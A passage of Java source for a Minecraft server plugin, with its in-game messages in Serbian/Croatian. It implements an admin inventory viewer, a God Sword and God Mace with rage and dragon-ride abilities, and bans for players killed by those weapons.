        ItemStack[] craftMatrix = target.getOpenInventory().getTopInventory().getSize() >= 10
                ? target.getOpenInventory().getTopInventory().getContents()
                : null;
        for (int i = 0; i < 9; i++) {
            gui.setItem(45 + i, (craftMatrix != null && i + 1 < craftMatrix.length) ? craftMatrix[i + 1] : null);
        }

        viewingTargets.put(admin.getUniqueId(), target.getUniqueId());
        admin.openInventory(gui);
    }

    @EventHandler
    public void onPinInvClick(InventoryClickEvent event) {
        if (!(event.getWhoClicked() instanceof Player admin)) return;
        if (!event.getView().getTitle().startsWith(PINVSEE_PREFIX)) return;

        UUID targetId = viewingTargets.get(admin.getUniqueId());
        if (targetId == null) return;
        Player target = Bukkit.getPlayer(targetId);
        if (target == null || !target.isOnline()) {
            event.setCancelled(true);
            return;
        }
        if (event.getRawSlot() >= 41 && event.getRawSlot() <= 44) {
            event.setCancelled(true);
            return;
        }

        Bukkit.getScheduler().runTask(this, () -> {
            Inventory top = event.getView().getTopInventory();
            PlayerInventory inv = target.getInventory();
            for (int i = 0; i < 36; i++) inv.setItem(i, top.getItem(i));
            ItemStack[] armor = new ItemStack[4];
            for (int i = 0; i < 4; i++) armor[i] = top.getItem(36 + i);
            inv.setArmorContents(armor);
            inv.setItemInOffHand(top.getItem(40));
        });
    }

    @EventHandler
    public void onInteract(PlayerInteractEvent event) {
        Action action = event.getAction();
        Player player = event.getPlayer();

        if (!altarSwordClaimed && endAltarPedestal != null && event.getClickedBlock() != null) {
            Location bLoc = event.getClickedBlock().getLocation().add(0.5, 1.0, 0.5);
            if (bLoc.getWorld().equals(endAltarPedestal.getWorld()) && bLoc.distanceSquared(endAltarPedestal) <= 2.25) {
                event.setCancelled(true);
                altarSwordClaimed = true;
                getConfig().set("altar_sword_claimed", true);
                saveConfig();
                if (altarSwordDisplayId != null && Bukkit.getEntity(altarSwordDisplayId) != null) {
                    Bukkit.getEntity(altarSwordDisplayId).remove();
                }
                player.getInventory().addItem(createGodSword());
                player.getWorld().strikeLightningEffect(endAltarPedestal);
                Bukkit.broadcastMessage(ChatColor.RED + "" + ChatColor.BOLD + player.getName()
                        + ChatColor.GOLD + " je preuzeo GOD SWORD sa End oltara!");
                return;
            }
        }

        if ((action == Action.LEFT_CLICK_AIR || action == Action.LEFT_CLICK_BLOCK) && activeDragons.containsKey(player.getUniqueId())) {
            shootDragonBall(player);
            event.setCancelled(true);
            return;
        }
        if (action != Action.RIGHT_CLICK_AIR && action != Action.RIGHT_CLICK_BLOCK) return;

        ItemStack item = event.getItem();
        if (isGodMace(item)) {
            if (player.isSneaking()) {
                startDragonRide(player);
                event.setCancelled(true);
                return;
            }
            activateRageOrGodMode(player, item, "RAGE MODE");
            return;
        }
        if (isGodSword(item)) {
            activateRageOrGodMode(player, item, "GOD MODE");
        }
    }

    private void activateRageOrGodMode(Player player, ItemStack weaponTemplate, String modeName) {
        long now = System.currentTimeMillis();
        long cooldownEnd = rageCooldowns.getOrDefault(player.getUniqueId(), 0L);
        if (now < cooldownEnd) {
            player.sendMessage(ChatColor.RED + modeName + " je na cooldownu! Jos " + ((cooldownEnd - now) / 1000L + 1) + "s.");
            return;
        }
        rageCooldowns.put(player.getUniqueId(), now + (RAGE_COOLDOWN_SECONDS * 1000L));
        player.addPotionEffect(new PotionEffect(PotionEffectType.STRENGTH, RAGE_DURATION_SECONDS * 20, 3, false, true, true));
        player.playSound(player.getLocation(), Sound.ENTITY_ENDER_DRAGON_GROWL, 1.0f, 1.2f);
        player.sendMessage(ChatColor.DARK_RED + "" + ChatColor.BOLD + modeName + " AKTIVIRAN! " + ChatColor.GRAY + "(Strength IV - " + RAGE_DURATION_SECONDS + "s)");

        ItemDisplay orbiting = player.getWorld().spawn(player.getLocation().add(1.6, 1.2, 0), ItemDisplay.class, entity -> {
            entity.setItemStack(weaponTemplate.clone());
            entity.setTransformation(new Transformation(new Vector3f(0f), new AxisAngle4f(0f, 0f, 0f, 1f), new Vector3f(0.85f), new AxisAngle4f(0f, 0f, 0f, 1f)));
            entity.setBillboard(Display.Billboard.FIXED);
            entity.setGlowing(true);
            entity.setGlowColorOverride(Color.RED);
        });

        Particle.DustOptions hugeRedDust = new Particle.DustOptions(Color.RED, 4.0f);
        Particle.DustOptions darkRedDust = new Particle.DustOptions(Color.fromRGB(150, 0, 0), 4.0f);

        new BukkitRunnable() {
            int ticksPassed = 0;
            final int maxTicks = RAGE_DURATION_SECONDS * 20;
            double angle = 0;

            @Override
            public void run() {
                if (!player.isOnline() || player.isDead() || ticksPassed >= maxTicks || !orbiting.isValid()) {
                    if (orbiting.isValid()) orbiting.remove();
                    cancel();
                    return;
                }
                angle += 0.35;
                Location nextLoc = player.getLocation().add(Math.cos(angle) * 1.6, 1.2 + Math.sin(angle * 2) * 0.25, Math.sin(angle) * 1.6);
                nextLoc.setYaw((float) Math.toDegrees(angle) * 2);
                nextLoc.setPitch(45f);
                orbiting.teleport(nextLoc);
                player.getWorld().spawnParticle(Particle.DUST, nextLoc, 20, 0.25, 0.25, 0.25, hugeRedDust);
                player.getWorld().spawnParticle(Particle.FLAME, nextLoc, 12, 0.15, 0.15, 0.15, 0.03);
                if (ticksPassed % 4 == 0) {
                    for (int i = 0; i < 16; i++) {
                        double ringAngle = (Math.PI * 2 / 16) * i;
                        player.getWorld().spawnParticle(Particle.DUST, player.getLocation().add(Math.cos(ringAngle) * 2.0, 0.3, Math.sin(ringAngle) * 2.0), 3, 0.05, 0.05, 0.05, darkRedDust);
                    }
                }
                ticksPassed += 2;
            }
        }.runTaskTimer(this, 0L, 2L);
    }

    @EventHandler
    public void onHitPlayer(EntityDamageByEntityEvent event) {
        if (!(event.getDamager() instanceof Player attacker) || !(event.getEntity() instanceof Player victim)) return;
        ItemStack item = attacker.getInventory().getItemInMainHand();
        if (!isGodMace(item) && !isGodSword(item)) return;
        victim.getWorld().strikeLightningEffect(victim.getLocation());
        victim.getWorld().spawnParticle(Particle.SOUL_FIRE_FLAME, victim.getLocation().add(0, 1, 0), 20, 0.4, 0.5, 0.4, 0.05);
        event.setDamage(event.getDamage() + 3.0);
    }

    @EventHandler
    public void onPlayerDeath(PlayerDeathEvent event) {
        Player victim = event.getEntity();
        addDeath(victim.getUniqueId());
        updateTabDeaths(victim);
        stopDragonRide(victim.getUniqueId());

        boolean hadMace = false;
        boolean hadSword = false;
        Iterator<ItemStack> it = event.getDrops().iterator();
        while (it.hasNext()) {
            ItemStack drop = it.next();
            if (isGodMace(drop)) {
                it.remove();
                hadMace = true;
            } else if (isGodSword(drop)) {
                it.remove();
                hadSword = true;
            }
        }
        if (hadMace) sealItemAt(victim.getLocation(), false);
        if (hadSword) sealItemAt(victim.getLocation(), true);

        Player killer = victim.getKiller();
        if (killer == null) return;
        ItemStack weapon = killer.getInventory().getItemInMainHand();

        if (isGodSword(weapon)) {
            String reason = ChatColor.translateAlternateColorCodes('&',
                    "&4&lBANOVAN SI SA GOD SWORD-OM!\n&7Ubica: &f" + killer.getName());
            getServer().getBanList(BanList.Type.NAME).addBan(victim.getName(), reason, null, killer.getName());
            Bukkit.broadcastMessage(ChatColor.DARK_RED + "" + ChatColor.BOLD + victim.getName()
                    + ChatColor.RED + " je trajno banovan od strane " + ChatColor.GOLD + killer.getName()
                    + ChatColor.RED + " (GOD SWORD)!");
            getServer().getScheduler().runTaskLater(this, () -> {
                if (victim.isOnline()) victim.kickPlayer(reason);
            }, 1L);
            return;
        }

        if (!isGodMace(weapon)) return;

        Date expires = Date.from(Instant.now().plus(Duration.ofHours(1)));
        String reason = ChatColor.translateAlternateColorCodes('&', "&c&lUbijen si sa GOD oruzjem!\n&7Banovan si na &f1 sat&7.");
        getServer().getBanList(BanList.Type.NAME).addBan(victim.getName(), reason, expires, killer.getName());
        getServer().getScheduler().runTaskLater(this, () -> {
            if (victim.isOnline()) victim.kickPlayer(reason);
        }, 1L);
    }

    private void startDragonRide(Player player) {
        long now = System.currentTimeMillis();
        if (now < dragonRideCooldowns.getOrDefault(player.getUniqueId(), 0L) || activeDragons.containsKey(player.getUniqueId())) return;
        dragonRideCooldowns.put(player.getUniqueId(), now + (DRAGON_RIDE_COOLDOWN_SECONDS * 1000L));
        EnderDragon dragon = player.getWorld().spawn(player.getLocation().add(0, 2, 0), EnderDragon.class, entity -> {
            entity.setPhase(EnderDragon.Phase.HOVER);
            entity.setAI(false);
            entity.setCustomName(ChatColor.LIGHT_PURPLE + "" + ChatColor.BOLD + player.getName() + "'s Dragon");
            entity.setCustomNameVisible(true);
        });
        dragon.addPassenger(player);
        activeDragons.put(player.getUniqueId(), dragon.getUniqueId());
        player.sendMessage(ChatColor.LIGHT_PURPLE + "DRAGON RIDE AKTIVIRAN! (10s)");

        new BukkitRunnable() {
            int ticks = 0;
            final int maxTicks = DRAGON_RIDE_DURATION_SECONDS * 20;

            @Override
            public void run() {
                if (!player.isOnline() || player.isDead() || !dragon.isValid() || dragon.isDead()
                        || !dragon.getPassengers().contains(player) || ticks >= maxTicks) {
                    stopDragonRide(player.getUniqueId());
                    cancel();
                    return;
                }
                Vector dir = player.getLocation().getDirection().normalize().multiply(0.9);
                Location nextLoc = dragon.getLocation().add(dir);
                nextLoc.setYaw(player.getLocation().getYaw() + 180f);
                nextLoc.setPitch(0f);
                dragon.teleport(nextLoc);
                ticks += 2;
            }
        }.runTaskTimer(this, 0L, 2L);
    }

    private void shootDragonBall(Player player) {
        long now = System.currentTimeMillis();
        if (now < fireballCooldowns.getOrDefault(player.getUniqueId(), 0L)) return;
        fireballCooldowns.put(player.getUniqueId(), now + DRAGON_FIREBALL_COOLDOWN_MS);
        Vector direction = player.getEyeLocation().getDirection().normalize();
        DragonFireball fireball = player.getWorld().spawn(player.getEyeLocation().add(direction.clone().multiply(2.0)), DragonFireball.class);
        fireball.setShooter(player);
        fireball.setDirection(direction.multiply(1.8));
        player.playSound(player.getLocation(), Sound.ENTITY_ENDER_DRAGON_SHOOT, 1.2f, 1.0f);
    }

    private void stopDragonRide(UUID playerId) {
        UUID dragonId = activeDragons.remove(playerId);
        if (dragonId != null) {
            Entity entity = Bukkit.getEntity(dragonId);
            if (entity instanceof EnderDragon dragon && dragon.isValid() && !dragon.isDead()) {
                dragon.eject();
                dragon.setHealth(0.0);
            }
        }
    }

    @EventHandler
    public void onDismount(EntityDismountEvent event) {
        if (event.getEntity() instanceof Player player && event.getDismounted() instanceof EnderDragon) {
            if (activeDragons.containsKey(player.getUniqueId())) stopDragonRide(player.getUniqueId());
        }
    }
}
